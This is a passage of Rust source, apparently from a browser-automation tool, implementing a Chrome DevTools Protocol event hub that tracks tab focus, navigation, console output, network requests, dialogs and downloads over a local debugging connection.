    remaining_in_flight: usize,
    console_errors_during_wait: usize,
    failed_requests_during_wait: usize,
}

/// Side effects emitted by pure `HubState::process_event` transitions so the
/// async event loop can execute CDP follow-up commands without holding the state lock.
enum HubSideEffect {
    AttachTarget {
        target_id: String,
        url: String,
    },
    AutoHandleDialog {
        session_id: String,
        accept: bool,
        prompt_text: Option<String>,
    },
    Broadcast(BrowserEventRecord),
}

fn is_idle_blocking_request(req: &InFlightRequest, now: Instant) -> bool {
    if matches!(req.resource_type.as_str(), "EventSource" | "WebSocket") {
        return false;
    }
    if req.url.starts_with("data:") || req.url.starts_with("blob:") {
        return false;
    }
    now.saturating_duration_since(req.started_at) < Duration::from_secs(30)
}

/// Choose the most likely active/focused tab among `pages` using tracked
/// visibility & focus timestamps from `BrowserEventHub`.
fn pick_active_target_id<'a>(
    pages: &'a [PageTarget],
    targets: &HashMap<String, TrackedTarget>,
    active_hint: Option<&str>,
) -> Option<&'a str> {
    if pages.is_empty() {
        return None;
    }

    // Prefer tabs currently known to be visible; break ties (e.g. multiple
    // browser windows) by most recent OS focus, then most recent visibility.
    let mut best_visible: Option<(&str, Option<Instant>, Option<Instant>)> = None;
    for page in pages {
        if let Some(t) = targets.get(&page.id)
            && t.visible
        {
            let candidate = (page.id.as_str(), t.last_focused_at, t.last_visible_at);
            let is_better = match best_visible {
                None => true,
                Some((_, best_focus, best_vis)) => {
                    (candidate.1, candidate.2) > (best_focus, best_vis)
                }
            };
            if is_better {
                best_visible = Some(candidate);
            }
        }
    }
    if let Some((id, _, _)) = best_visible {
        return Some(id);
    }

    // Fall back to explicit active hint if that tab is still open.
    if let Some(hint) = active_hint
        && let Some(p) = pages.iter().find(|p| p.id == hint)
    {
        return Some(p.id.as_str());
    }

    None
}

struct HubState {
    next_seq: u64,
    targets: HashMap<String, TrackedTarget>,
    session_to_target: HashMap<String, String>,
    target_to_session: HashMap<String, String>,
    attaching: HashSet<String>,
    active_target_id: Option<String>,
    events: VecDeque<BrowserEventRecord>,
    console: VecDeque<ConsoleEntry>,
    in_flight: HashMap<String, InFlightRequest>,
    network: VecDeque<NetworkEntry>,
    pending_dialogs: HashMap<String, DialogInfo>,
    dialog_policy: DialogPolicy,
    downloads: HashMap<String, DownloadInfo>,
    last_network_change: HashMap<String, Instant>,
}

impl HubState {
    fn new() -> Self {
        Self {
            next_seq: 1,
            targets: HashMap::new(),
            session_to_target: HashMap::new(),
            target_to_session: HashMap::new(),
            attaching: HashSet::new(),
            active_target_id: None,
            events: VecDeque::with_capacity(MAX_EVENT_LOG),
            console: VecDeque::with_capacity(MAX_CONSOLE_LOG),
            in_flight: HashMap::new(),
            network: VecDeque::with_capacity(MAX_NETWORK_LOG),
            pending_dialogs: HashMap::new(),
            dialog_policy: DialogPolicy::Manual,
            downloads: HashMap::new(),
            last_network_change: HashMap::new(),
        }
    }

    fn alloc_seq(&mut self) -> u64 {
        let seq = self.next_seq;
        self.next_seq += 1;
        seq
    }

    fn record_event(
        &mut self,
        category: &str,
        event: &str,
        target_id: Option<String>,
        summary: String,
        details: Option<serde_json::Value>,
    ) -> BrowserEventRecord {
        let rec = BrowserEventRecord {
            seq: self.alloc_seq(),
            timestamp_ms: now_epoch_ms(),
            category: category.to_string(),
            event: event.to_string(),
            target_id,
            summary,
            details,
        };
        push_capped(&mut self.events, rec.clone(), MAX_EVENT_LOG);
        rec
    }

    fn update_target_visibility(
        &mut self,
        target_id: &str,
        visible: bool,
        focused: bool,
        reason: &str,
        url: Option<&str>,
        title: Option<&str>,
    ) -> Option<BrowserEventRecord> {
        let now = Instant::now();
        let entry = self
            .targets
            .entry(target_id.to_string())
            .or_insert_with(|| {
                TrackedTarget::new(target_id.to_string(), String::new(), String::new())
            });

        let prev_visible = entry.visible;
        let prev_focused = entry.focused;
        entry.visible = visible;
        entry.focused = focused;
        if let Some(u) = url
            && !u.is_empty()
        {
            entry.url = u.to_string();
        }
        if let Some(t) = title
            && !t.is_empty()
        {
            entry.title = t.to_string();
        }
        if visible {
            entry.last_visible_at = Some(now);
        }
        if focused {
            entry.last_focused_at = Some(now);
        }

        let target_url = entry.url.clone();
        let target_title = entry.title.clone();

        if visible && (focused || reason != "init" || self.active_target_id.is_none()) {
            self.active_target_id = Some(target_id.to_string());
        } else if !visible && self.active_target_id.as_deref() == Some(target_id) {
            // Re-point active_target_id to another visible target if one exists.
            let next_visible = self
                .targets
                .values()
                .filter(|t| t.visible && t.id != target_id)
                .max_by_key(|t| (t.last_focused_at, t.last_visible_at))
                .map(|t| t.id.clone());
            if let Some(next_id) = next_visible {
                self.active_target_id = Some(next_id);
            }
        }

        // Only emit a focus timeline event on real transitions (not duplicate init probes).
        if (visible && !prev_visible) || (focused && !prev_focused && reason != "init") {
            let label = if target_title.is_empty() {
                target_url.as_str()
            } else {
                target_title.as_str()
            };
            return Some(self.record_event(
                "focus",
                "tab_focus",
                Some(target_id.to_string()),
                format!("Active tab switched ({reason}): {label}"),
                Some(serde_json::json!({
                    "visible": visible,
                    "focused": focused,
                    "reason": reason,
                    "url": target_url,
                    "title": target_title,
                })),
            ));
        }

        None
    }

    fn process_event(
        &mut self,
        session_id: Option<&str>,
        method: &str,
        params: &serde_json::Value,
    ) -> Vec<HubSideEffect> {
        let mut effects = Vec::new();
        let target_id_for_session = session_id
            .and_then(|sid| self.session_to_target.get(sid))
            .cloned();

        match method {
            "Target.targetCreated" => {
                if let Some(info) = params.get("targetInfo")
                    && info.get("type").and_then(|v| v.as_str()) == Some("page")
                    && let Some(id) = info.get("targetId").and_then(|v| v.as_str())
                {
                    let url = info
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let title = info
                        .get("title")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    if should_ignore_page_url(&url) {
                        return effects;
                    }
                    let is_new = !self.targets.contains_key(id);
                    self.targets
                        .entry(id.to_string())
                        .and_modify(|t| {
                            if !title.is_empty() {
                                t.title = title.clone();
                            }
                            if !url.is_empty() {
                                t.url = url.clone();
                            }
                        })
                        .or_insert_with(|| {
                            TrackedTarget::new(id.to_string(), title.clone(), url.clone())
                        });

                    if is_new {
                        let rec = self.record_event(
                            "target",
                            "target_created",
                            Some(id.to_string()),
                            format!(
                                "Tab opened: {}",
                                if url.is_empty() { "(blank)" } else { &url }
                            ),
                            Some(serde_json::json!({ "url": url, "title": title })),
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }

                    if !self.target_to_session.contains_key(id) && !self.attaching.contains(id) {
                        effects.push(HubSideEffect::AttachTarget {
                            target_id: id.to_string(),
                            url,
                        });
                    }
                }
            }

            "Target.targetInfoChanged" => {
                if let Some(info) = params.get("targetInfo")
                    && info.get("type").and_then(|v| v.as_str()) == Some("page")
                    && let Some(id) = info.get("targetId").and_then(|v| v.as_str())
                {
                    let url = info
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let title = info
                        .get("title")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    if should_ignore_page_url(&url) {
                        return effects;
                    }
                    let changed = if let Some(existing) = self.targets.get_mut(id) {
                        let diff = existing.url != url || existing.title != title;
                        existing.url = url.clone();
                        existing.title = title.clone();
                        diff
                    } else {
                        self.targets.insert(
                            id.to_string(),
                            TrackedTarget::new(id.to_string(), title.clone(), url.clone()),
                        );
                        true
                    };
                    if changed {
                        let rec = self.record_event(
                            "target",
                            "target_changed",
                            Some(id.to_string()),
                            format!("Tab updated: {} ({})", title, url),
                            Some(serde_json::json!({ "url": url, "title": title })),
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Target.targetDestroyed" => {
                if let Some(id) = params.get("targetId").and_then(|v| v.as_str()) {
                    let removed = self.targets.remove(id);
                    if let Some(sid) = self.target_to_session.remove(id) {
                        self.session_to_target.remove(&sid);
                    }
                    self.attaching.remove(id);
                    self.pending_dialogs.remove(id);
                    self.last_network_change.remove(id);
                    self.in_flight.retain(|_, req| req.target_id != id);
                    if self.active_target_id.as_deref() == Some(id) {
                        self.active_target_id = self
                            .targets
                            .values()
                            .filter(|t| t.visible)
                            .max_by_key(|t| (t.last_focused_at, t.last_visible_at))
                            .map(|t| t.id.clone());
                    }
                    if let Some(t) = removed {
                        let rec = self.record_event(
                            "target",
                            "target_destroyed",
                            Some(id.to_string()),
                            format!(
                                "Tab closed: {}",
                                if t.title.is_empty() { t.url } else { t.title }
                            ),
                            None,
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Target.detachedFromTarget" => {
                if let Some(sid) = params.get("sessionId").and_then(|v| v.as_str())
                    && let Some(tid) = self.session_to_target.remove(sid)
                {
                    if self.target_to_session.get(&tid).map(String::as_str) == Some(sid) {
                        self.target_to_session.remove(&tid);
                    }
                    self.attaching.remove(&tid);
                }
            }

            "Runtime.bindingCalled" => {
                if params.get("name").and_then(|v| v.as_str()) == Some("__archonVisibility")
                    && let Some(tid) = target_id_for_session
                    && let Some(payload_str) = params.get("payload").and_then(|v| v.as_str())
                    && let Ok(payload) = serde_json::from_str::<serde_json::Value>(payload_str)
                {
                    let visible = payload.get("state").and_then(|v| v.as_str()) == Some("visible");
                    let focused = payload
                        .get("focused")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false);
                    let reason = payload
                        .get("reason")
                        .and_then(|v| v.as_str())
                        .unwrap_or("visibilitychange");
                    let url = payload.get("url").and_then(|v| v.as_str());
                    let title = payload.get("title").and_then(|v| v.as_str());
                    if let Some(rec) =
                        self.update_target_visibility(&tid, visible, focused, reason, url, title)
                    {
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Runtime.consoleAPICalled" => {
                if let Some(tid) = target_id_for_session {
                    let level = params
                        .get("type")
                        .and_then(|v| v.as_str())
                        .unwrap_or("log")
                        .to_string();
                    let args = params
                        .get("args")
                        .and_then(|v| v.as_array())
                        .map(Vec::as_slice)
                        .unwrap_or(&[]);
                    let message = format_cdp_console_args(args);
                    let url = params
                        .pointer("/stackTrace/callFrames/0/url")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_owned);
                    let line = params
                        .pointer("/stackTrace/callFrames/0/lineNumber")
                        .and_then(|v| v.as_i64())
                        .map(|l| l + 1);
                    let seq = self.alloc_seq();
                    let entry = ConsoleEntry {
                        seq,
                        timestamp_ms: now_epoch_ms(),
                        target_id: tid.clone(),
                        level: level.clone(),
                        message: message.clone(),
                        url: url.clone(),
                        line,
                    };
                    push_capped(&mut self.console, entry, MAX_CONSOLE_LOG);

                    if matches!(level.as_str(), "error" | "warning" | "assert") {
                        let truncated: String = message.chars().take(200).collect();
                        let rec = self.record_event(
                            "console",
                            &format!("console_{level}"),
                            Some(tid),
                            format!("[console.{level}] {truncated}"),
                            Some(serde_json::json!({ "level": level, "url": url, "line": line })),
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Runtime.exceptionThrown" => {
                if let Some(tid) = target_id_for_session
                    && let Some(details) = params.get("exceptionDetails")
                {
                    let (message, url, line) = format_cdp_exception(details);
                    let seq = self.alloc_seq();
                    let entry = ConsoleEntry {
                        seq,
                        timestamp_ms: now_epoch_ms(),
                        target_id: tid.clone(),
                        level: "exception".into(),
                        message: message.clone(),
                        url: url.clone(),
                        line,
                    };
                    push_capped(&mut self.console, entry, MAX_CONSOLE_LOG);

                    let truncated: String = message.chars().take(200).collect();
                    let rec = self.record_event(
                        "exception",
                        "exception_thrown",
                        Some(tid),
                        format!("Uncaught JS exception: {truncated}"),
                        Some(serde_json::json!({ "url": url, "line": line })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Page.frameStartedLoading" => {
                if let Some(tid) = target_id_for_session {
                    if let Some(t) = self.targets.get_mut(&tid) {
                        t.is_loading = true;
                    }
                    self.last_network_change.insert(tid.clone(), Instant::now());
                    let rec = self.record_event(
                        "navigation",
                        "frame_started_loading",
                        Some(tid),
                        "Page started loading".into(),
                        None,
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Page.frameNavigated" => {
                if let Some(tid) = target_id_for_session
                    && let Some(frame) = params.get("frame")
                    && frame.get("parentId").is_none()
                {
                    let url = frame
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    if let Some(t) = self.targets.get_mut(&tid) {
                        t.url = url.clone();
                        t.last_navigation_at = Some(Instant::now());
                    }
                    let rec = self.record_event(
                        "navigation",
                        "frame_navigated",
                        Some(tid),
                        format!("Navigated to {url}"),
                        Some(serde_json::json!({ "url": url })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Page.frameStoppedLoading" | "Page.loadEventFired" => {
                if let Some(tid) = target_id_for_session {
                    if let Some(t) = self.targets.get_mut(&tid) {
                        t.is_loading = false;
                        t.last_load_finished_at = Some(Instant::now());
                    }
                    self.last_network_change.insert(tid.clone(), Instant::now());
                    let rec = self.record_event(
                        "navigation",
                        "load_complete",
                        Some(tid),
                        "Page load finished".into(),
                        Some(serde_json::json!({ "source": method })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Page.javascriptDialogOpening" => {
                if let Some(tid) = target_id_for_session {
                    let dialog_type = params
                        .get("type")
                        .and_then(|v| v.as_str())
                        .unwrap_or("alert")
                        .to_string();
                    let message = params
                        .get("message")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let default_prompt = params
                        .get("defaultPrompt")
                        .and_then(|v| v.as_str())
                        .filter(|s| !s.is_empty())
                        .map(str::to_owned);
                    let url = params
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();

                    let info = DialogInfo {
                        target_id: tid.clone(),
                        dialog_type: dialog_type.clone(),
                        message: message.clone(),
                        default_prompt: default_prompt.clone(),
                        url: url.clone(),
                        opened_at_ms: now_epoch_ms(),
                    };
                    self.pending_dialogs.insert(tid.clone(), info);

                    let policy = self.dialog_policy;
                    let rec = self.record_event(
                        "dialog",
                        "dialog_opened",
                        Some(tid.clone()),
                        format!(
                            "JS {dialog_type} dialog opened: {message:?} (policy={})",
                            policy.as_str()
                        ),
                        Some(serde_json::json!({
                            "type": dialog_type,
                            "message": message,
                            "default_prompt": default_prompt,
                            "url": url,
                            "policy": policy.as_str(),
                        })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));

                    if let Some(sid) = session_id {
                        match policy {
                            DialogPolicy::AutoAccept => {
                                effects.push(HubSideEffect::AutoHandleDialog {
                                    session_id: sid.to_string(),
                                    accept: true,
                                    prompt_text: default_prompt,
                                });
                            }
                            DialogPolicy::AutoDismiss => {
                                effects.push(HubSideEffect::AutoHandleDialog {
                                    session_id: sid.to_string(),
                                    accept: false,
                                    prompt_text: None,
                                });
                            }
                            DialogPolicy::Manual => {}
                        }
                    }
                }
            }

            "Page.javascriptDialogClosed" => {
                if let Some(tid) = target_id_for_session {
                    self.pending_dialogs.remove(&tid);
                    let accepted = params
                        .get("result")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false);
                    let rec = self.record_event(
                        "dialog",
                        "dialog_closed",
                        Some(tid),
                        format!("JS dialog closed (accepted={accepted})"),
                        Some(serde_json::json!({ "accepted": accepted })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Network.requestWillBeSent" => {
                if let Some(tid) = target_id_for_session
                    && let Some(req_id) = params.get("requestId").and_then(|v| v.as_str())
                {
                    let url = params
                        .pointer("/request/url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    if url.starts_with("data:") {
                        return effects;
                    }
                    let method_str = params
                        .pointer("/request/method")
                        .and_then(|v| v.as_str())
                        .unwrap_or("GET")
                        .to_string();
                    let resource_type = params
                        .get("type")
                        .and_then(|v| v.as_str())
                        .unwrap_or("Other")
                        .to_string();
                    let key = format!("{tid}:{req_id}");
                    let now = Instant::now();
                    self.in_flight.insert(
                        key,
                        InFlightRequest {
                            target_id: tid.clone(),
                            method: method_str,
                            url,
                            resource_type,
                            started_at: now,
                            started_at_ms: now_epoch_ms(),
                            status: None,
                            mime_type: None,
                        },
                    );
                    self.last_network_change.insert(tid, now);
                }
            }

            "Network.responseReceived" => {
                if let Some(tid) = target_id_for_session
                    && let Some(req_id) = params.get("requestId").and_then(|v| v.as_str())
                {
                    let key = format!("{tid}:{req_id}");
                    let status = params.pointer("/response/status").and_then(|v| v.as_u64());
                    let mime_type = params
                        .pointer("/response/mimeType")
                        .and_then(|v| v.as_str())
                        .map(str::to_owned);
                    let resp_url = params
                        .pointer("/response/url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let method_str = if let Some(req) = self.in_flight.get_mut(&key) {
                        req.status = status;
                        req.mime_type = mime_type.clone();
                        req.method.clone()
                    } else {
                        "GET".to_string()
                    };
                    if let Some(code) = status
                        && code >= 400
                    {
                        let rec = self.record_event(
                            "network",
                            "network_http_error",
                            Some(tid),
                            format!("HTTP {code} {method_str} {resp_url}"),
                            Some(serde_json::json!({
                                "status": code,
                                "method": method_str,
                                "url": resp_url,
                                "mime_type": mime_type,
                            })),
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Network.loadingFinished" => {
                if let Some(tid) = target_id_for_session
                    && let Some(req_id) = params.get("requestId").and_then(|v| v.as_str())
                {
                    let key = format!("{tid}:{req_id}");
                    let now = Instant::now();
                    self.last_network_change.insert(tid.clone(), now);
                    if let Some(req) = self.in_flight.remove(&key) {
                        let duration_ms =
                            now.saturating_duration_since(req.started_at).as_millis() as u64;
                        let encoded_bytes =
                            params.get("encodedDataLength").and_then(|v| v.as_f64());
                        let summary = format!("{} {}", req.method, req.url);
                        let seq = self.alloc_seq();
                        let entry = NetworkEntry {
                            seq,
                            timestamp_ms: now_epoch_ms(),
                            target_id: req.target_id,
                            method: req.method,
                            url: req.url,
                            resource_type: req.resource_type,
                            state: "completed".into(),
                            status: req.status,
                            mime_type: req.mime_type,
                            duration_ms: Some(duration_ms),
                            encoded_bytes,
                            error_text: None,
                        };
                        push_capped(&mut self.network, entry, MAX_NETWORK_LOG);
                        let rec = BrowserEventRecord {
                            seq: self.alloc_seq(),
                            timestamp_ms: now_epoch_ms(),
                            category: "network".into(),
                            event: "network_finished".into(),
                            target_id: Some(tid),
                            summary,
                            details: None,
                        };
                        // Broadcast internally so `wait_idle` wakes up immediately, without
                        // flooding the user-facing unified event log with every asset request.
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            "Network.loadingFailed" => {
                if let Some(tid) = target_id_for_session
                    && let Some(req_id) = params.get("requestId").and_then(|v| v.as_str())
                {
                    let key = format!("{tid}:{req_id}");
                    let now = Instant::now();
                    self.last_network_change.insert(tid.clone(), now);
                    let error_text = params
                        .get("errorText")
                        .and_then(|v| v.as_str())
                        .unwrap_or("request failed")
                        .to_string();
                    let canceled = params
                        .get("canceled")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false);
                    if let Some(req) = self.in_flight.remove(&key) {
                        let duration_ms =
                            now.saturating_duration_since(req.started_at).as_millis() as u64;
                        let seq = self.alloc_seq();
                        let entry = NetworkEntry {
                            seq,
                            timestamp_ms: now_epoch_ms(),
                            target_id: req.target_id.clone(),
                            method: req.method.clone(),
                            url: req.url.clone(),
                            resource_type: req.resource_type.clone(),
                            state: "failed".into(),
                            status: req.status,
                            mime_type: req.mime_type,
                            duration_ms: Some(duration_ms),
                            encoded_bytes: None,
                            error_text: Some(error_text.clone()),
                        };
                        push_capped(&mut self.network, entry, MAX_NETWORK_LOG);
                        if !canceled {
                            let rec = self.record_event(
                                "network",
                                "network_failed",
                                Some(tid),
                                format!(
                                    "Network failed ({error_text}): {} {}",
                                    req.method, req.url
                                ),
                                Some(serde_json::json!({
                                    "method": req.method,
                                    "url": req.url,
                                    "resource_type": req.resource_type,
                                    "error_text": error_text,
                                })),
                            );
                            effects.push(HubSideEffect::Broadcast(rec));
                        } else {
                            let rec = BrowserEventRecord {
                                seq: self.alloc_seq(),
                                timestamp_ms: now_epoch_ms(),
                                category: "network".into(),
                                event: "network_canceled".into(),
                                target_id: Some(tid),
                                summary: String::new(),
                                details: None,
                            };
                            effects.push(HubSideEffect::Broadcast(rec));
                        }
                    }
                }
            }

            "Browser.downloadWillBegin" => {
                if let Some(guid) = params.get("guid").and_then(|v| v.as_str()) {
                    let url = params
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    let suggested = params
                        .get("suggestedFilename")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    self.downloads.insert(
                        guid.to_string(),
                        DownloadInfo {
                            guid: guid.to_string(),
                            url: url.clone(),
                            suggested_filename: suggested.clone(),
                            state: "inProgress".into(),
                            received_bytes: 0.0,
                            total_bytes: 0.0,
                            updated_at_ms: now_epoch_ms(),
                        },
                    );
                    let rec = self.record_event(
                        "download",
                        "download_begin",
                        None,
                        format!("Browser download started: {suggested} ({url})"),
                        Some(serde_json::json!({
                            "guid": guid,
                            "url": url,
                            "suggested_filename": suggested,
                        })),
                    );
                    effects.push(HubSideEffect::Broadcast(rec));
                }
            }

            "Browser.downloadProgress" => {
                if let Some(guid) = params.get("guid").and_then(|v| v.as_str()) {
                    let state = params
                        .get("state")
                        .and_then(|v| v.as_str())
                        .unwrap_or("inProgress")
                        .to_string();
                    let received = params
                        .get("receivedBytes")
                        .and_then(|v| v.as_f64())
                        .unwrap_or(0.0);
                    let total = params
                        .get("totalBytes")
                        .and_then(|v| v.as_f64())
                        .unwrap_or(0.0);
                    let filename = if let Some(dl) = self.downloads.get_mut(guid) {
                        dl.state = state.clone();
                        dl.received_bytes = received;
                        dl.total_bytes = total;
                        dl.updated_at_ms = now_epoch_ms();
                        dl.suggested_filename.clone()
                    } else {
                        guid.to_string()
                    };
                    if state == "completed" || state == "canceled" {
                        let rec = self.record_event(
                            "download",
                            "download_progress",
                            None,
                            format!(
                                "Browser download {state}: {filename} ({} bytes)",
                                received as u64
                            ),
                            Some(serde_json::json!({
                                "guid": guid,
                                "state": state,
                                "received_bytes": received,
                                "total_bytes": total,
                            })),
                        );
                        effects.push(HubSideEffect::Broadcast(rec));
                    }
                }
            }

            _ => {}
        }

        effects
    }
}

async fn fetch_browser_ws_url(port: u16) -> Result<String> {
    let url = format!("http://127.0.0.1:{port}/json/version");
    let info: serde_json::Value = reqwest::get(&url)
        .await
        .with_context(|| format!("Failed to query CDP browser endpoint at {url}"))?
        .json()
        .await
        .context("Failed to parse CDP /json/version response")?;
    info.get("webSocketDebuggerUrl")
        .and_then(|v| v.as_str())
        .map(str::to_owned)
        .ok_or_else(|| anyhow::anyhow!("CDP /json/version response missing 'webSocketDebuggerUrl'"))
}

/// Persistent browser-level CDP event hub.
///
/// Maintains a single multiplexed WebSocket connection to Chrome's browser
/// target (`/devtools/browser/...`), subscribes to target lifecycle events,
/// attaches flattened sessions to open page targets, and streams real-time
/// tab focus, navigation, console/exception, network, dialog, and download
/// state without polling.
struct BrowserEventHub {
    port: u16,
    connected: AtomicBool,
    next_id: AtomicU64,
    outgoing_tx: mpsc::UnboundedSender<String>,
    pending: Arc<std::sync::Mutex<HashMap<u64, oneshot::Sender<Result<serde_json::Value>>>>>,
    state: Arc<std::sync::Mutex<HubState>>,
    broadcast_tx: broadcast::Sender<BrowserEventRecord>,
    tasks: std::sync::Mutex<Vec<tokio::task::AbortHandle>>,
}

impl BrowserEventHub {
    async fn connect(port: u16) -> Result<Arc<Self>> {
        let ws_url = fetch_browser_ws_url(port).await?;
        info!("Connecting BrowserEventHub to {ws_url}");
        let (ws, _) = connect_async(&ws_url)
            .await
            .with_context(|| format!("BrowserEventHub WebSocket connection failed at {ws_url}"))?;

        let (mut ws_sink, mut ws_stream) = ws.split();
        let (outgoing_tx, mut outgoing_rx) = mpsc::unbounded_channel::<String>();
        let (broadcast_tx, _) = broadcast::channel(EVENT_BROADCAST_CAPACITY);

        let hub = Arc::new(Self {
            port,
            connected: AtomicBool::new(true),
            next_id: AtomicU64::new(1),
            outgoing_tx,
            pending: Arc::new(std::sync::Mutex::new(HashMap::new())),
            state: Arc::new(std::sync::Mutex::new(HubState::new())),
            broadcast_tx,
            tasks: std::sync::Mutex::new(Vec::new()),
        });

        let writer_hub = Arc::clone(&hub);
        let writer_handle = tokio::spawn(async move {
            while let Some(msg) = outgoing_rx.recv().await {
                if let Err(e) = ws_sink.send(Message::text(msg)).await {
                    debug!("BrowserEventHub writer closed: {e}");
                    break;
                }
            }
            writer_hub.connected.store(false, Ordering::SeqCst);
        });

        let reader_hub = Arc::clone(&hub);
        let reader_handle = tokio::spawn(async move {
            while let Some(frame) = ws_stream.next().await {
                match frame {
                    Ok(Message::Text(text)) => {
                        let Ok(json) = serde_json::from_str::<serde_json::Value>(text.as_str())
                        else {
                            continue;
                        };
                        if let Some(id) = json.get("id").and_then(|v| v.as_u64()) {
                            let tx = reader_hub
                                .pending
                                .lock()
                                .ok()
                                .and_then(|mut map| map.remove(&id));
                            if let Some(tx) = tx {
                                if let Some(err) = json.get("error") {
                                    let _ = tx.send(Err(anyhow::anyhow!("CDP error: {err}")));
                                } else {
                                    let res = json
                                        .get("result")
                                        .cloned()
                                        .unwrap_or(serde_json::Value::Null);
                                    let _ = tx.send(Ok(res));
                                }
                            }
                        } else if let Some(method) = json.get("method").and_then(|v| v.as_str()) {
                            let sid = json.get("sessionId").and_then(|v| v.as_str());
                            let params = json
                                .get("params")
                                .cloned()
                                .unwrap_or(serde_json::Value::Null);
                            let effects = {
                                match reader_hub.state.lock() {
                                    Ok(mut st) => st.process_event(sid, method, &params),
                                    Err(_) => Vec::new(),
                                }
                            };
                            reader_hub.dispatch_side_effects(effects);
                        }
                    }
                    Ok(Message::Close(_)) => break,
                    Ok(_) => {}
                    Err(e) => {
                        debug!("BrowserEventHub reader error: {e}");
                        break;
                    }
                }
            }

            reader_hub.connected.store(false, Ordering::SeqCst);
            if let Ok(mut pending) = reader_hub.pending.lock() {
                for (_, tx) in pending.drain() {
                    let _ = tx.send(Err(anyhow::anyhow!("BrowserEventHub WebSocket closed")));
                }
            }
            debug!("BrowserEventHub reader exited (port {})", reader_hub.port);
        });

        if let Ok(mut tasks) = hub.tasks.lock() {
            tasks.push(writer_handle.abort_handle());
            tasks.push(reader_handle.abort_handle());
        }

        // Enable target discovery across the entire browser.
        hub.send_cmd(
            None,
            "Target.setDiscoverTargets",
            serde_json::json!({ "discover": true }),
        )
        .await?;

        // Enable download progress events without changing Chrome's default download behavior.
        let _ = hub
            .send_cmd_timeout(
                None,
                "Browser.setDownloadBehavior",
                serde_json::json!({ "behavior": "default", "eventsEnabled": true }),
                Duration::from_secs(2),
            )
            .await;

        // Deterministically attach to all currently open page targets so initial
        // focus/visibility state is populated before the first browser action runs.
        if let Ok(res) = hub
            .send_cmd_timeout(
                None,
                "Target.getTargets",
                serde_json::json!({}),
                Duration::from_secs(3),
            )
            .await
            && let Some(infos) = res.get("targetInfos").and_then(|v| v.as_array())
        {
            let mut initial_pages = Vec::new();
            for info in infos {
                if info.get("type").and_then(|v| v.as_str()) != Some("page") {
                    continue;
                }
                let Some(id) = info.get("targetId").and_then(|v| v.as_str()) else {
                    continue;
                };
                let url = info.get("url").and_then(|v| v.as_str()).unwrap_or("");
                let title = info.get("title").and_then(|v| v.as_str()).unwrap_or("");
                if should_ignore_page_url(url) {
                    continue;
                }
                if let Ok(mut st) = hub.state.lock() {
                    st.targets.entry(id.to_string()).or_insert_with(|| {
                        TrackedTarget::new(id.to_string(), title.into(), url.into())
                    });
                }
                initial_pages.push((id.to_string(), url.to_string()));
            }

            let mut handles = Vec::with_capacity(initial_pages.len());
            for (tid, url) in initial_pages {
                let h = Arc::clone(&hub);
                handles.push(tokio::spawn(async move {
                    let _ = h.attach_page_target(&tid, Some(&url)).await;
                }));
            }
            for h in handles {
                let _ = timeout(Duration::from_secs(3), h).await;
            }
        }

        info!("BrowserEventHub ready on port {port}");
        Ok(hub)
    }

    fn is_connected(&self) -> bool {
        self.connected.load(Ordering::SeqCst)
    }

    fn dispatch_side_effects(self: &Arc<Self>, effects: Vec<HubSideEffect>) {
        for effect in effects {
            match effect {
                HubSideEffect::Broadcast(rec) => {
                    let _ = self.broadcast_tx.send(rec);
                }
                HubSideEffect::AttachTarget { target_id, url } => {
                    let hub = Arc::clone(self);
                    tokio::spawn(async move {
                        if let Err(e) = hub.attach_page_target(&target_id, Some(&url)).await {
                            debug!("BrowserEventHub attach failed for target {target_id}: {e}");
                        }
                    });
                }
                HubSideEffect::AutoHandleDialog {
                    session_id,
                    accept,
                    prompt_text,
                } => {
                    let hub = Arc::clone(self);
                    tokio::spawn(async move {
                        let mut params = serde_json::json!({ "accept": accept });
                        if let Some(txt) = prompt_text {
                            params["promptText"] = serde_json::json!(txt);
                        }
                        if let Err(e) = hub
                            .send_cmd_timeout(
                                Some(&session_id),
                                "Page.handleJavaScriptDialog",
                                params,
                                Duration::from_secs(3),
                            )
                            .await
                        {
                            debug!("BrowserEventHub auto-handle dialog failed: {e}");
                        }
                    });
                }
            }
        }
    }

    async fn send_cmd(
        &self,
        session_id: Option<&str>,
        method: &str,
        params: serde_json::Value,
    ) -> Result<serde_json::Value> {
        self.send_cmd_timeout(
            session_id,
            method,
            params,
            Duration::from_secs(HUB_CMD_TIMEOUT_SECS),
        )
        .await
    }

    async fn send_cmd_timeout(
        &self,
        session_id: Option<&str>,
        method: &str,
        params: serde_json::Value,
        dur: Duration,
    ) -> Result<serde_json::Value> {
        if !self.is_connected() {
